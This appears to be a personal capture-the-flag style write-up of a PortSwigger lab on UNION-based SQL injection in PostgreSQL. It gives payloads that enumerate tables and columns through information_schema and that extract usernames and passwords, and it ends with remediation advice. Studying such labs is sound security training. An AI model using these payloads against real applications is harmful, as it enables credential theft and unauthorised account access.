# SQL Injection – Listing Database Contents (Non-Oracle Databases)

**Platform:** PortSwigger Web Security Academy  
**Category:** SQL Injection  
**Difficulty:** Practitioner  
**Database:** PostgreSQL  
**Status:** Solved

**Official Lab:** [SQL injection attack, listing the database contents on non-Oracle databases](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)

## 1. Lab Overview

This lab demonstrates how UNION-based SQL Injection can be used to enumerate database contents in non-Oracle databases.

The objective is to identify database tables, discover their columns, retrieve user credentials, and access the administrator account.

## 2. Key Concepts

| Concept | Simple Explanation |
|---|---|
| SQL Injection | A vulnerability that allows attackers to interfere with database queries through user input. |
| UNION | Combines the results of two SELECT queries. |
| information_schema | Contains information about database objects, such as tables and columns. |
| Table | Stores related information in rows and columns. |
| Column | Represents a specific type of information in a table. |
| Enumeration | Collecting information about database structure. |
| PostgreSQL | An open-source relational database management system. |

## 3. Methodology & Enumeration

### Step 1 – Identify Database Tables

**Purpose:** Discover the names of tables available in the database.

**Payload:**

```sql
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```

**How it works:**
- `UNION` combines query results.
- `SELECT` retrieves data.
- `table_name` returns table names.
- `information_schema.tables` provides information about database tables.
- `NULL` fills the second selected column.
- `--` comments out the remaining SQL query.

**Finding:**

Identified table: `users_mpccrm`

### Step 2 – Identify Table Columns

**Purpose:** Discover the columns inside the identified users table.

**Payload:**

```sql
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_mpccrm'--
```

**How it works:**
- `column_name` retrieves column names.
- `information_schema.columns` contains database column metadata.
- `WHERE` filters results for the specified table.
- `users_mpccrm` specifies the target table.

**Findings:**

| Column | Purpose |
|---|---|
| `email` | Stores email addresses |
| `username_fzcoyt` | Stores usernames |
| `password_pczrwj` | Stores passwords |

### Step 3 – Retrieve User Records

**Purpose:** Retrieve usernames and their corresponding passwords from the identified table.

**Payload:**

```sql
'+UNION+SELECT+username_fzcoyt,+password_pczrwj+FROM+users_mpccrm--
```

**How it works:**
- `username_fzcoyt` selects the username field.
- `password_pczrwj` selects the password field.
- `FROM` specifies the source table.
- `users_mpccrm` is the identified table.

### Step 4 – Administrator Account

Identify the record belonging to the administrator account and use its password to complete the lab through the login page.

## 4. Enumeration Summary

| Stage | Result |
|---|---|
| Database | PostgreSQL |
| Table identified | `users_mpccrm` |
| Username column | `username_fzcoyt` |
| Password column | `password_pczrwj` |
| Email column | `email` |
| Final objective | Administrator login |

## 5. Key Takeaways

- UNION-based SQL Injection can expose information from database tables.
- `information_schema` helps enumerate database structures.
- Table enumeration comes before column enumeration.
- Column enumeration helps identify sensitive fields.
- Database metadata can reveal useful information about an application's backend.

## 6. Remediation

- Use parameterized queries and prepared statements.
- Never directly concatenate untrusted input into SQL queries.
- Apply least-privilege database permissions.
- Validate input appropriately.
- Avoid exposing sensitive database information.

## References

- [PortSwigger – SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PostgreSQL – Information Schema](https://www.postgresql.org/docs/current/information-schema.html)

---

*Documented as part of my Offensive Security Knowledge Base.*
